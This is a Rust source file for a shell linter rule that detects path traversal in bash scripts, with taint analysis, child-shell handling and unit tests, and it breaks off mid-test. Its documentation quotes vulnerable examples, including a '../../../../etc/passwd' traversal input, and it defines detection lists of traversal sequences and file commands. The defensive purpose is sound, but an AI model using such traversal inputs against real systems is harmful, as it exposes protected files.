//! SEC010: Path Traversal Vulnerabilities
//!
//! **Rule**: Detect path traversal risks in file operations
//!
//! **Why this matters**:
//! Path traversal vulnerabilities allow attackers to access files outside intended directories
//! by using sequences like `../` or absolute paths. This can lead to unauthorized file access,
//! data theft, or system compromise.
//!
//! **Auto-fix**: Manual review required (context-dependent validation needed)
//!
//! ## Examples
//!
//! ❌ **CRITICAL VULNERABILITY**:
//! ```bash
//! # Dangerous - user could provide "../../../../etc/passwd"
//! cp "$USER_FILE" /destination/
//! cat "$INPUT_PATH"
//! tar -xf "$ARCHIVE"  # Could extract outside intended directory
//!
//! # Dangerous - no validation of path
//! mkdir -p "$USER_DIR"
//! cd "$USER_PATH"
//! ```
//!
//! ✅ **SAFE ALTERNATIVES**:
//! ```bash
//! # Validate path doesn't contain ../
//! if [[ "$USER_FILE" == *".."* ]] || [[ "$USER_FILE" == /* ]]; then
//!     echo "Invalid path" >&2
//!     exit 1
//! fi
//! cp "$USER_FILE" /destination/
//!
//! # Use realpath to resolve and validate
//! REAL_PATH=$(realpath -m "$USER_FILE")
//! if [[ "$REAL_PATH" != /safe/base/path/* ]]; then
//!     echo "Path outside allowed directory" >&2
//!     exit 1
//! fi
//! ```

use crate::linter::shell_words::{Script, ScriptCommand, ShellWord, WordRole};
use crate::linter::taint::{self, TaintKind, TaintMap};
use crate::linter::{Diagnostic, LintResult, Severity, Span};
use std::collections::BTreeMap;
use std::sync::LazyLock;

/// File operation commands that are path traversal vectors
const FILE_OPS: &[&str] = &["cp", "mv", "cat", "tar", "unzip", "rm", "mkdir", "cd", "ln"];

/// Patterns that indicate potential path traversal
const TRAVERSAL_PATTERNS: &[&str] = &[
    "..",  // Parent directory reference
    "../", // Parent directory path
    "/..", // Absolute parent reference
];

/// Check file operations for path traversal risks.
///
/// GH-227: a file operation is a traversal risk only when the path expression
/// can be influenced from outside the script. The old implementation asked
/// `contains_unvalidated_variable` alone, which matched `mkdir -p "$OUT_DIR"`
/// on the substring `DIR` even for a literal path.
fn check_file_ops(line: &str, line_num: usize, taint: &TaintMap, result: &mut LintResult) {
    let kind = taint.line_taint(line_num, line);
    if kind == TaintKind::Clean {
        return;
    }
    for file_op in FILE_OPS {
        let Some(cmd_col) = find_command(line, file_op) else {
            continue;
        };
        if !contains_unvalidated_variable(line, file_op, kind) {
            continue;
        }
        let span = Span::new(line_num + 1, cmd_col + 1, line_num + 1, line.len());
        let diag = Diagnostic::new(
            "SEC010",
            severity_for(kind),
            format!(
                "Path traversal risk in {} - validate paths don't contain '..' or start with '/'",
                file_op
            ),
            span,
        );
        result.add(diag);
        break;
    }
}

/// GH-227: grade the severity by provenance.
///
/// Proven external input reaching an unguarded path is a vulnerability and
/// keeps exit code 2. A variable this file never assigns is a *guess* about
/// the environment, and a guess must not break a build.
fn severity_for(kind: TaintKind) -> Severity {
    match kind {
        TaintKind::External => Severity::Error,
        _ => Severity::Warning,
    }
}

/// Check for explicit traversal patterns (e.g. ".." in literal paths)
fn check_traversal_patterns(line: &str, line_num: usize, result: &mut LintResult) {
    if !contains_file_operation(line)
        || line.contains("BASH_SOURCE")
        || line.contains("dirname")
        || is_validation_context(line)
    {
        return;
    }
    let Some(pos) = TRAVERSAL_PATTERNS.iter().find_map(|p| line.find(p)) else {
        return;
    };
    let span = Span::new(line_num + 1, pos + 1, line_num + 1, line.len());
    result.add(Diagnostic::new(
        "SEC010",
        Severity::Warning,
        "Path contains traversal sequence '..' - ensure this is intentional and validated",
        span,
    ));
}

fn build_unsafe_line_sevs(
    unsafe_lines: Vec<(usize, usize, Severity)>,
) -> BTreeMap<usize, (usize, Severity)> {
    let mut map: BTreeMap<usize, (usize, Severity)> = BTreeMap::new();
    for (line_1based, line_len, severity) in unsafe_lines {
        map.entry(line_1based)
            .and_modify(|e| {
                if severity == Severity::Error {
                    e.1 = Severity::Error;
                }
            })
            .or_insert((line_len, severity));
    }
    map
}

fn check_line_with_child_sev(
    masked: &str,
    line_num: usize,
    taint: &TaintMap,
    child_sev: Option<(usize, Severity)>,
    result: &mut LintResult,
) {
    let ln1 = line_num + 1;
    match child_sev {
        Some((_, Severity::Error)) => {}
        Some((line_len, warn_sev)) => {
            let mut tmp = LintResult::new();
            check_file_ops(masked, line_num, taint, &mut tmp);
            if tmp.diagnostics.iter().any(|d| d.severity == Severity::Error) {
                for d in tmp.diagnostics {
                    result.add(d);
                }
            } else {
                let span = Span::new(ln1, 1, ln1, line_len);
                result.add(Diagnostic::new(
                    "SEC010",
                    warn_sev,
                    "Path traversal risk in child shell - validate forwarded arguments don't contain '..' or start with '/'",
                    span,
                ));
            }
        }
        None => check_file_ops(masked, line_num, taint, result),
    }
}

/// Check for path traversal vulnerabilities
pub fn check(source: &str) -> LintResult {
    let mut result = LintResult::new();
    let taint = taint::analyze(source);
    // GH-227: the body of a quoted heredoc is data, not shell. The taint pass
    // deliberately ignores it, so the rule must ignore it too — otherwise a
    // variable "assigned" inside the body reads as unknown-provenance and the
    // rule fires on a line the script never executes.
    let heredoc_body = crate::linter::heredoc::quoted_heredoc_lines(source);

    let script = Script::new(source);
    let child_analysis = analyze_child_shells(&script, &taint);
    let unsafe_line_sev = build_unsafe_line_sevs(child_analysis.unsafe_lines);
    for (&line_1based, &(line_len, severity)) in &unsafe_line_sev {
        if severity == Severity::Error {
            let span = Span::new(line_1based, 1, line_1based, line_len);
            result.add(Diagnostic::new(
                "SEC010",
                severity,
                "Path traversal risk in child shell - validate forwarded arguments don't contain '..' or start with '/'",
                span,
            ));
        }
    }
    let masked_source = apply_masks(source, &child_analysis.masks);

    let mut cwd = CwdTaint::default();
    for (line_num, (line, masked)) in source.lines().zip(masked_source.lines()).enumerate() {
        let trimmed = line.trim();

        if trimmed.starts_with('#')
            || is_heredoc_pattern(line)
            || heredoc_body.contains(&(line_num + 1))
        {
            continue;
        }

        check_line_with_child_sev(
            masked,
            line_num,
            &taint,
            unsafe_line_sev.get(&(line_num + 1)).copied(),
            &mut result,
        );
        check_traversal_patterns(line, line_num, &mut result);
        track_cwd_taint(masked, line_num, &taint, &mut cwd, &mut result);
    }

    result
}

/// GH-336 (multi-line): an unvalidated `cd "$VAR"` leaves the working directory
/// attacker-influenced for every later line, until a `cd` to a literal path.
/// The per-line check cannot see that, so a later `rm` whose operands are
/// relative literals is flagged here, at the severity of the `cd`'s taint.
#[derive(Default)]
struct CwdTaint {
    kind: Option<TaintKind>,
}

fn track_cwd_taint(
    line: &str,
    line_num: usize,
    taint: &TaintMap,
    cwd: &mut CwdTaint,
    result: &mut LintResult,
) {
    let Some(cd_col) = find_command(line, "cd") else {
        if let (Some(kind), Some(rm_col)) = (cwd.kind, find_command(line, "rm")) {
            let args = line.get(rm_col + 2..).unwrap_or("");
            // Strip quotes so `rm -rf "/tmp/x"` is read as absolute, not relative.
            let operands: Vec<&str> = args
                .split_whitespace()
                .filter(|t| !t.starts_with('-'))
                .map(|t| t.trim_matches(|c| c == '"' || c == '\''))
                .collect();
            let relative_literal = !operands.is_empty()
                && operands
                    .iter()
                    .all(|t| !t.contains('$') && !t.starts_with('/') && !t.starts_with('~'));
            if relative_literal {
                let span = Span::new(line_num + 1, rm_col + 1, line_num + 1, line.len());
                result.add(Diagnostic::new(
                    "SEC010",
                    severity_for(kind),
                    "Path traversal risk in rm - working directory was changed by an unvalidated cd on an earlier line",
                    span,
                ));
            }
        }
        return;
    };
    let args = line.get(cd_col + 2..).unwrap_or("");
    let target = args
        .split(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | '|'))
        .find(|t| !t.is_empty())
        .unwrap_or("");
    if target.contains('$') {
        let kind = taint.line_taint(line_num, line);
        if kind != TaintKind::Clean {
            cwd.kind = Some(kind);
        }
    } else {
        cwd.kind = None;
    }
}

fn is_pure_single_quoted(raw: &str) -> bool {
    raw.len() >= 2
        && raw.starts_with('\'')
        && raw.ends_with('\'')
        && !raw[1..raw.len() - 1].contains('\'')
}

fn is_shell_name(name: &str) -> bool {
    matches!(name, "sh" | "bash" | "dash" | "ksh")
}

fn is_positional_or_special(v: &str) -> bool {
    (!v.is_empty() && v.bytes().all(|b| b.is_ascii_digit()))
        || matches!(v, "@" | "*" | "#" | "?" | "-" | "$" | "!" | "_")
}

fn is_suspicious_user_var(v: &str) -> bool {
    let upper = v.to_uppercase();
    USER_INPUT_PATTERNS.iter().any(|p| upper.contains(p))
}

fn word_has_external_taint(w: &ShellWord, cmd_line: usize, taint: &TaintMap) -> bool {
    taint::raw_var_names(&w.raw).iter().any(|v| {
        taint.var_taint(cmd_line, v) == TaintKind::External
            || taint.var_taint(cmd_line + 1, v) == TaintKind::External
            || is_suspicious_user_var(v)
    }) || taint::has_external_cmd(&w.raw)
        || taint::cmd_sub_taint(&w.raw) == TaintKind::External
        || w.substitutions
            .iter()
            .any(|s| taint::has_external_cmd(&s.text))
}

fn line_sets_positional(line: &str) -> bool {
    let mut from = 0;
    while let Some(rel) = line.get(from..).and_then(|s| taint::word_pos(s, "set")) {
        let after = from + rel + 3;
        let rest = line.get(after..).unwrap_or("");
        let stmt = rest.split([';', '&', '|']).next().unwrap_or("");
        if rest.contains("$(") || rest.contains('`') || stmt.contains(" --") || stmt.contains('$') {
            return true;
        }
        from = after;
    }
    false
}

struct ChildShellAnalysis {
    masks: Vec<(usize, usize)>,
    unsafe_lines: Vec<(usize, usize, Severity)>,
}

static RE_SHELL_FUNC: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r"(?:\bfunction\s+(?:sh|bash|dash|zsh|ksh|sudo|doas|env|nice|nohup|timeout|stdbuf|ionice|chrt|taskset|setsid|xargs|command|builtin|time|busybox)\b|\b(?:sh|bash|dash|zsh|ksh|sudo|doas|env|nice|nohup|timeout|stdbuf|ionice|chrt|taskset|setsid|xargs|command|builtin|time|busybox)\s*\(\s*\))",
    )
    .expect("valid regex")
});

fn is_pure_set_option_word(w: &ShellWord, skip_opt_arg: &mut bool) -> bool {
    if !w.expansions.is_empty()
        || !w.substitutions.is_empty()
        || w.raw.contains("$'")
        || w.raw.contains("$\"")
    {
        return false;
    }
    if *skip_opt_arg {
        *skip_opt_arg = false;
        return true;
    }
    if matches!(w.literal.as_str(), "--" | "-") {
        return false;
    }
    let is_o_opt = (w.literal.starts_with('-') || w.literal.starts_with('+'))
        && !w.literal.starts_with("--")
        && w.literal.ends_with('o');
    if is_o_opt {
        *skip_opt_arg = true;
        return true;
    }
    w.literal.starts_with('-') || w.literal.starts_with('+')
}

fn cmd_sets_positional(c: &ScriptCommand) -> bool {
    let words = c.words();
    let Some(set_idx) = words
        .iter()
        .position(|w| w.role == WordRole::CommandName && w.literal == "set")
    else {
        return false;
    };
    let mut skip_opt_arg = false;
    words[set_idx + 1..]
        .iter()
        .any(|w| !is_pure_set_option_word(w, &mut skip_opt_arg))
}

fn inner_cmd_is_unsafe(c: &ScriptCommand) -> bool {
    let bad_set_hist = c.words().iter().any(|w| w.literal == "set")
        && c.words().iter().any(|w| {
            w.literal.starts_with('-') && !w.literal.starts_with("--") && w.literal.contains('H')
        });
    if cmd_sets_positional(c)
        || bad_set_hist
        || c.words()
            .iter()
            .filter(|w| w.role == WordRole::Reserved)
            .count()
            >= 8
    {
        return true;
    }
    c.words().iter().any(|w| {
        let base = w.literal.rsplit('/').next().unwrap_or(&w.literal);
        let dynamic_cmd = w.role == WordRole::CommandName
            && (!w.expansions.is_empty()
                || !w.substitutions.is_empty()
                || w.raw.contains("$'")
                || w.raw.contains("$\"")
                || (w.raw != "[" && w.raw.contains(['*', '?', '['])));
        let bad_cmd = matches!(
            base,
            "read"
                | "readarray"
                | "mapfile"
                | "eval"
                | "exec"
                | "source"
                | "alias"
                | "enable"
                | "function"
                | "printenv"
                | "env"
                | "trap"
                | "coproc"
                | "declare"
                | "typeset"
                | "xargs"
                | "sh"
                | "bash"
                | "dash"
                | "zsh"
                | "ksh"
                | "getopts"
                | "history"
                | "histexpand"
                | "fc"
                | "shopt"
        ) || (base == "local"
            && c.words()[1..].iter().any(|a| a.literal.starts_with('-')))
            || w.literal == ".";
        let bad_path = w.literal.starts_with("PATH=") || w.literal.starts_with("PATH+=");
        let sub_external = c.parent.is_some()
            && taint::is_external_cmd_name(base)
            && (w.role == WordRole::CommandName || base != "ssh" || taint::has_external_cmd(&w.raw));
        dynamic_cmd || bad_cmd || bad_path || sub_external
    })
}

fn child_sub_cmd_is_pure_query(c: &ScriptCommand) -> bool {
    let words = c.words();
    c.redirects.is_empty()
        && words.len() >= 3
        && words.iter().all(|w| {
            w.expansions.is_empty()
                && w.substitutions.is_empty()
                && !w.raw.contains("$'")
                && !w.raw.contains("$\"")
        })
        && words[0].role == WordRole::CommandName
        && words[0].literal == "git"
        && words[1].literal == "rev-list"
        && words[2..].iter().any(|w| w.literal == "--count")
        && words[2..].iter().all(|w| {
            matches!(
                w.literal.as_str(),
                "--count" | "--merges" | "--no-merges" | "--all" | "HEAD"
            )
        })
}

fn child_body_subs_are_safe(inner: &str, inner_script: &Script<'_>) -> bool {
    if !inner.contains("$(") {
        return true;
    }
    if inner
        .lines()
        .filter(|l| l.contains("$("))
        .any(|l| !l.trim_start().starts_with("[ \"$(git rev-list "))
    {
        return false;
    }
    let sub_cmds: Vec<&ScriptCommand> = inner_script
        .commands()
        .iter()
        .filter(|c| c.parent.is_some())
        .collect();
    !sub_cmds.is_empty()
        && inner.matches("$(").count() == sub_cmds.len()
        && sub_cmds.into_iter().all(child_sub_cmd_is_pure_query)
}

fn child_body_self_clean(inner: &str) -> bool {
    if inner.contains("()")
        || inner.contains('`')
        || inner.contains("${!")
        || inner.contains("ENVIRON")
        || inner.contains("SYMTAB")
        || inner.contains("/proc")
    {
        return false;
    }
    let inner_script = Script::new(inner);
    if !child_body_subs_are_safe(inner, &inner_script)
        || inner_script
            .commands()
            .iter()
            .any(|c| !(c.parent.is_some() && child_sub_cmd_is_pure_query(c)) && inner_cmd_is_unsafe(c))
        || inner_script
            .case_patterns()
            .iter()
            .any(taint::word_is_case_pattern_dangerous)
    {
        return false;
    }
    if taint::word_pos(inner, "read").is_some()
        || taint::word_pos(inner, "readarray").is_some()
        || taint::word_pos(inner, "mapfile").is_some()
        || inner.lines().any(line_sets_positional)
    {
        return false;
    }
    true
}

fn is_c_flag(raw: &str) -> bool {
    raw.starts_with('-')
        && !raw.starts_with("--")
        && raw.contains('c')
        && !raw.contains(['i', 'l', 'x'])
}

fn find_shell_c_body_idx(words: &[ShellWord]) -> Option<(usize, usize)> {
    let has_wrapper = words.iter().any(|w| w.role == WordRole::Reserved);
    let cmd_idx = words.iter().enumerate().position(|(i, w)| {
        w.expansions.is_empty()
            && w.substitutions.is_empty()
            && is_shell_name(w.literal.rsplit('/').next().unwrap_or(&w.literal))
            && (w.role == WordRole::CommandName
                || (has_wrapper
                    && w.role == WordRole::Argument
                    && words[i + 1..].iter().any(|f| is_c_flag(&f.raw))))
    })?;
    let c_flag_rel = words[cmd_idx + 1..].iter().position(|w| is_c_flag(&w.raw))?;
    let body_idx = cmd_idx + 1 + c_flag_rel + 1;
    let body_w = words.get(body_idx)?;
    is_pure_single_quoted(&body_w.raw).then_some((cmd_idx, body_idx))
}

fn is_unsafe_child_shell_flag(lit: &str) -> bool {
    matches!(
        lit,
        "-i" | "-l" | "-x" | "--rcfile" | "--init-file" | "--login" | "--interactive"
    ) || lit.starts_with("--rcfile=")
        || lit.starts_with("--init-file=")
        || (lit.starts_with('-') && !lit.starts_with("--") && lit.contains(['i', 'l', 'x']))
}

fn is_unsafe_child_env_word(lit: &str) -> bool {
    taint::word_touches_shell_env(lit)
        || lit.starts_with("IFS=")
        || (lit.starts_with("HOME=") && lit != "HOME=/nonexistent")
}

fn child_shell_other_words_safe(
    c: &ScriptCommand,
    code_cmds: &[&ScriptCommand],
    script: &Script<'_>,
    (cmd_idx, body_idx): (usize, usize),
    cmd_line_1based: usize,
    taint: &TaintMap,
) -> bool {
    let cmd_line = cmd_line_1based.saturating_sub(1);
    let same_stage_exec = code_cmds
        .iter()
        .filter(|o| o.pipeline == c.pipeline && o.stage == c.stage)
        .count()
        > 1;
    let has_prior_assign = code_cmds.iter().any(|o| {
        script.position(o.start()).0 == cmd_line_1based
            && o.start() < c.start()
            && o.words().iter().any(|w| {
                w.role == WordRole::AssignPrefix
                    || w.raw.contains('=')
                    || matches!(
                        w.literal.as_str(),
                        "export"
                            | "local"
                            | "readonly"
                            | "declare"
                            | "typeset"
                            | "read"
                            | "readarray"
                            | "mapfile"
                            | "for"
                            | "select"
                    )
            })
    });
    let io_safe = c.stage == 0 && c.redirects.iter().all(|&(op, _)| op != b'<');
    io_safe
        && !same_stage_exec
        && !has_prior_assign
        && c.words().iter().enumerate().all(|(i, w)| {
            if i == body_idx {
                return true;
            }
            if i > cmd_idx && i < body_idx && is_unsafe_child_shell_flag(&w.literal) {
                return false;
            }
            let base = w.literal.rsplit('/').next().unwrap_or(&w.literal);
            w.substitutions.is_empty()
                && !w.raw.contains("$(")
                && !w.raw.contains('`')
                && !w.raw.contains("{}")
                && !is_unsafe_child_env_word(&w.literal)
                && !matches!(base, "xargs" | "find" | "eval" | "coproc" | "source" | ".")
                && !word_has_external_taint(w, cmd_line, taint)
        })
}

struct UnsafeChildFlags {
    force_error: bool,
    has_suspicious_body_var: bool,
}

fn unsafe_child_line_severity(flags: &UnsafeChildFlags) -> Option<Severity> {
    if flags.force_error {
        Some(Severity::Error)
    } else if flags.has_suspicious_body_var {
        Some(Severity::Warning)
    } else {
        None
    }
}

fn collect_unsafe_child_lines(
    script: &Script<'_>,
    inner: &str,
    body_line_1based: usize,
    flags: &UnsafeChildFlags,
    unsafe_lines: &mut Vec<(usize, usize, Severity)>,
) {
    for (i, line) in inner.lines().enumerate() {
        let unquoted = line.replace(['"', '\''], " ");
        let has_dynamic = contains_file_operation(&unquoted)
            && (!taint::raw_var_names(line).is_empty()
                || line.contains("$(")
                || line.contains('`'));
        if !has_dynamic {
            continue;
        }
        if let Some(sev) = unsafe_child_line_severity(flags) {
            let ln = body_line_1based + i;
            unsafe_lines.push((ln, script.line(ln).len(), sev));
        }
    }
}

fn script_shadows_shell(script: &Script<'_>) -> bool {
    if taint::source_has_exotic_parser_syntax(script.source()) {
        return true;
    }
    let joined = script.source().replace("\\\r\n", "").replace("\\\n", "");
    RE_SHELL_FUNC.is_match(&joined)
        || script
            .commands_that_run()
            .any(taint::cmd_is_shell_meta_dangerous)
        || script
            .case_patterns()
            .iter()
            .any(taint::word_is_case_pattern_dangerous)
}

fn analyze_one_child_shell(
    c: &ScriptCommand,
    code_cmds: &[&ScriptCommand],
    script: &Script<'_>,
    taint: &TaintMap,
    outer_shadows_shell: bool,
    out: &mut ChildShellAnalysis,
) {
    let words = c.words();
    let Some((cmd_idx, body_idx)) = find_shell_c_body_idx(words) else {
        return;
    };
    let body_w = &words[body_idx];
    let cmd_line_1based = script.position(c.start()).0;
    let body_line_1based = script.position(body_w.col.saturating_sub(1)).0;
    let cmd_line = cmd_line_1based.saturating_sub(1);
    let other_words_safe = !outer_shadows_shell
        && child_shell_other_words_safe(
            c,
            code_cmds,
            script,
            (cmd_idx, body_idx),
            cmd_line_1based,
            taint,
        );
    let inner = &body_w.raw[1..body_w.raw.len() - 1];
    let body_self_clean = child_body_self_clean(inner);
    let non_pos_vars: Vec<String> = taint::raw_var_names(&body_w.raw)
        .into_iter()
        .filter(|v| !is_positional_or_special(v))
        .collect();
    let has_external_body_var = non_pos_vars.iter().any(|v| {
        taint.var_taint(cmd_line, v) == TaintKind::External
            || taint.var_taint(cmd_line + 1, v) == TaintKind::External
    });
    let has_suspicious_body_var = non_pos_vars.iter().any(|v| is_suspicious_user_var(v));
    if other_words_safe && body_self_clean && !has_external_body_var && !has_suspicious_body_var {
        let w_start = body_w.col.saturating_sub(1);
        let w_end = w_start + body_w.raw.len();
        if w_start + 1 < w_end.saturating_sub(1) {
            out.masks.push((w_start + 1, w_end - 1));
        }
        return;
    }
    let multi_assign = words
        .iter()
        .filter(|w| w.role == WordRole::AssignPrefix)
        .count()
        > 1;
    let flags = UnsafeChildFlags {
        force_error: !body_self_clean
            || has_external_body_var
            || !other_words_safe
            || multi_assign,
        has_suspicious_body_var,
    };
    collect_unsafe_child_lines(
        script,
        inner,
        body_line_1based,
        &flags,
        &mut out.unsafe_lines,
    );
}

fn analyze_child_shells(script: &Script<'_>, taint: &TaintMap) -> ChildShellAnalysis {
    let outer_shadows_shell = script_shadows_shell(script);
    let code_cmds: Vec<_> = script.code().collect();
    let mut out = ChildShellAnalysis {
        masks: Vec::new(),
        unsafe_lines: Vec::new(),
    };
    for c in &code_cmds {
        analyze_one_child_shell(c, &code_cmds, script, taint, outer_shadows_shell, &mut out);
    }
    out
}

fn apply_masks(source: &str, masks: &[(usize, usize)]) -> String {
    if masks.is_empty() {
        return source.to_string();
    }
    let mut bytes = source.as_bytes().to_vec();
    for &(start, end) in masks {
        let hi = end.min(bytes.len());
        for b in bytes.get_mut(start..hi).into_iter().flatten() {
            if *b != b'\n' && *b != b'\r' {
                *b = b' ';
            }
        }
    }
    String::from_utf8(bytes).unwrap_or_else(|_| source.to_string())
}

/// Find a command in a line (word boundary detection)
fn find_command(line: &str, cmd: &str) -> Option<usize> {
    for (pos, _) in line.match_indices(cmd) {
        let before_ok = line[..pos]
            .chars()
            .next_back()
            .is_none_or(|c| matches!(c, ' ' | '\t' | ';' | '&' | '|' | '(' | '\n'));
        let after_ok = line[pos + cmd.len()..]
            .chars()
            .next()
            .is_none_or(|c| matches!(c, ' ' | '\t' | ';' | '&' | '|' | ')'));
        if before_ok && after_ok {
            return Some(pos);
        }
    }
    None
}

/// Issue #73: Known-safe patterns that should not trigger SEC010
// These are checked as exact variable names (with $ or ${} wrapper)
const SAFE_VAR_PATTERNS: &[&str] = &[
    "$PWD",        // Current directory is intentional
    "${PWD}",      // Current directory is intentional
    "$HOME",       // User's home directory is safe
    "${HOME}",     // User's home directory is safe
    "$TMPDIR",     // Temp directory is safe
    "${TMPDIR}",   // Temp directory is safe
    "BASH_SOURCE", // Script's own directory is safe
    "dirname",     // dirname of script is safe
    "XDG_",        // XDG directories are safe
];

/// Substrings that suggest untrusted or user-provided input.
///
/// GH-227 note: this is a NAME heuristic over the whole line, not a dataflow
/// fact. It is now only one of two necessary conditions — `check_file_ops`
/// also requires `crate::linter::taint` to say the line can be influenced from
/// outside the script.
const USER_INPUT_PATTERNS: &[&str] = &[
    "USER",      // USER_FILE, USER_PATH, etc.
    "INPUT",     // INPUT_PATH, INPUT_FILE, etc.
    "UPLOAD",    // Uploaded files
    "ARCHIVE",   // Archive files (could be user-provided)
    "UNTRUSTED", // Explicitly untrusted
    "EXTERNAL",  // External input
    "REMOTE",    // Remote data
    "ARG",       // Command line arguments
    "NAME",      // Could be user-provided name
    "FILE",      // Generic file variables
    "PATH",      // Generic path variables (but not PATH env var)
    "DIR",       // Generic directory variables
];

/// Issue #73: the line uses only patterns known to be safe.
fn is_known_safe_line(line: &str) -> bool {
    if SAFE_VAR_PATTERNS.iter().any(|p| line.contains(p)) {
        return true;
    }
    // Script directory parent (..) with BASH_SOURCE is intentional:
    // `cd "$(dirname "${BASH_SOURCE[0]}")/.."`
    line.contains("dirname") && line.contains("..")
}

/// Every `PATH` mention on the line is the `PATH` environment variable.
fn only_path_env_var(line: &str) -> bool {
    if !line.contains("$PATH") && !line.contains("${PATH}") {
        return false;
    }
    let path_count = line.matches("PATH").count();
    let dollar_path_count = line.matches("$PATH").count() + line.matches("${PATH}").count();
    path_count == dollar_path_count
}

/// Check if line contains unvalidated variable in file operation
fn contains_unvalidated_variable(line: &str, _cmd: &str, kind: TaintKind) -> bool {
    // Look for variable usage: $VAR, ${VAR}, "$VAR"
    if !line.contains('$') {
        return false;
    }

    if is_known_safe_line(line) || only_path_env_var(line) {
        return false;
    }

    // GH-336: proven External taint is the signal; do not also demand that the
    // line's text happen to contain a suspicious substring (the old whole-line
    // heuristic matched "ARG" inside "cargo" and so keyed on the command).
    if kind == TaintKind::External {
        return true;
    }

    // Otherwise the NAME heuristic, applied to the variable names only.
    let names = variable_names_text(line).to_uppercase();
    USER_INPUT_PATTERNS
        .iter()
        .any(|pattern| names.contains(pattern))
}

/// The identifiers interpolated on the line (`$X`, `${X}`), concatenated.
fn variable_names_text(line: &str) -> String {
    let mut out = String::new();
    let mut rest = line;
    while let Some(i) = rest.find('$') {
        rest = rest[i + 1..].trim_start_matches('{');
        let end = rest
            .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
            .unwrap_or(rest.len());
        out.push_str(&rest[..end]);
        out.push(' ');
        rest = &rest[end..];
    }
    out
}

/// Check if line contains any file operation
fn contains_file_operation(line: &str) -> bool {
    FILE_OPS.iter().any(|op| find_command(line, op).is_some())
}

/// Check if this is a validation context (checking for ..)
fn is_validation_context(line: &str) -> bool {
    // Common validation patterns
    let validation_keywords = ["if", "case", "grep", "=~", "==", "!="];

    validation_keywords.iter().any(|kw| line.contains(kw))
}

/// Issue #106: Check if this is a heredoc pattern
/// Heredocs like `cat <<EOF` or `cat <<'EOF'` are not file reads
fn is_heredoc_pattern(line: &str) -> bool {
    // Check for heredoc operators: << or <<<
    if line.contains("<<") {
        // Common heredoc patterns with file commands
        // cat <<EOF, cat <<'EOF', cat <<"EOF", cat <<-EOF
        // Also handles here-string: cat <<<
        let heredoc_patterns = [
            "cat <<", "cat<<<", "cat <<-", "echo <<", "read <<", "tee <<",
        ];

        for pattern in &heredoc_patterns {
            if line.contains(pattern) {
                return true;
            }
        }

        // Also check for $(...) containing heredoc
        // e.g., content=$(cat <<EOF ... EOF)
        if line.contains("$(cat <<") || line.contains("$(cat<<") {
            return true;
        }
    }

    false
}

#[cfg(test)]
#[path = "sec010_tests_sec010_detec.rs"]
mod tests_ext;

#[cfg(test)]
#[path = "sec010_tests_gh336.rs"]
mod tests_gh336;

#[cfg(test)]
mod only_path_env_var_tests {
    use super::only_path_env_var;

    #[test]
    fn test_only_path_env_var_bare_and_braced_expansion() {
        assert!(only_path_env_var("echo $PATH"));
        assert!(only_path_env_var("cat ${PATH}/bin"));
    }

    #[test]
    fn test_only_path_env_var_whole_line_is_expansion() {
        // Boundary: the expansion is the entire line.
        assert!(only_path_env_var("$PATH"));
    }

    #[test]
    fn test_only_path_env_var_equal_bare_and_expanded_mentions() {
        // One expansion of each form, two mentions in total: still only PATH.
        assert!(only_path_env_var("echo ${PATH} $PATH"));
    }

    #[test]
    fn test_only_path_env_var_bare_name_beside_expansion_is_false() {
        // The bare `PATH=` assignment mentions PATH without expanding it.
        assert!(!only_path_env_var("echo $PATH; PATH=/tmp"));
        assert!(!only_path_env_var("PATH=/x:$PATH"));
    }

    #[test]
    fn test_only_path_env_var_no_expansion_is_false() {
        assert!(!only_path_env_var("echo hello"));
        assert!(!only_path_env_var("echo PATH"));
        // One character short of the variable name.
        assert!(!only_path_env_var("echo $PAT"));
        assert!(!only_path_env_var(""));
    }
}

#[cfg(test)]
mod sec010_child_and_taint_tests {
    use super::*;

    fn has_error(s: &str) -> bool {
        check(s)
            .diagnostics
            .iter()
            .any(|d| d.severity == Severity::Error)
    }

    #[test]
    fn test_sec010_fp_fixes_green() {
        assert!(!has_error(
            "got=$(awk '{print $1}' /etc/hosts)\nrm -f \"$got\"\n"
        ));
        assert!(!has_error(
            "t=$(mktemp ~/.ssh/.tmpkey.XXXXXX)\nrm -f \"$t\"\n"
        ));
        assert!(!has_error("fp=$(ssh-keygen -lf /tmp/k)\nrm -f \"$fp\"\n"));
        assert!(!has_error(
            "t=$(mktemp /tmp/x.XXXXXX)\nsh -c '\n  rm -f \"$1\"\n' _ \"$t\"\n"
        ));
        assert!(!has_error(
            "t=$(mktemp /tmp/x.XXXXXX)\nsudo -u user sh -c '\n  cd \"$1\"\n' _ \"$t\"\n"
        ));
        assert!(!has_error(
            "t=$(mktemp /tmp/x.XXXXXX)\nsh -c 'rm -f \"$1\"' _ \"$t\"\n"
        ));
        assert!(!has_error(
            "t=$(mktemp /tmp/x.XXXXXX)\nbash -c 'set -euo pipefail\nrm -f \"$1\"\n' _ \"$t\"\n"
        ));
        assert!(!has_error(
            "find /tmp/work -type f | while read -r f; do\n  rm -f \"$f\"\ndone\n"
        ));
        assert!(!has_error(
            "d=/tmp/work\nl=/tmp/locks\n(cd \"$d\" && find . ! -type d) | cut -c3- | awk 'NR==FNR{a[$2];next} !($0 in a)' \"$l\"/*.sha256 - | while read -r f; do\n  rm -f \"$f\"\ndone\n"
        ));
        assert!(!has_error(
            "d=/tmp/work\n(cd \"$d\" && find . -type f) | cut -f2 \\\n  | awk '{print $1}' | while read -r f; do\n  rm -f \"$f\"\ndone\n"
        ));
        assert!(!has_error(
            "l=/usr/local/lib/android-libs\nfrom() { cat \"$l/$1\"-*.sha256 | cut -c67- | while read -r p; do printf 'url = \"%s/%s\"\\n' \"$2\" \"$p\"; done; }\n"
        ));
        assert!(!has_error(
            "t=$(sudo -u user mktemp -d)\nsudo -u user env -i HOME=/nonexistent PATH=/usr/bin:/bin sh -c '\n  cd \"$1\" && git init -q -b main r && cd r &&\n  [ \"$(git rev-list --count --merges HEAD)\" = 1 ]' _ \"$t\"\n"
        ));
        assert!(!has_error(
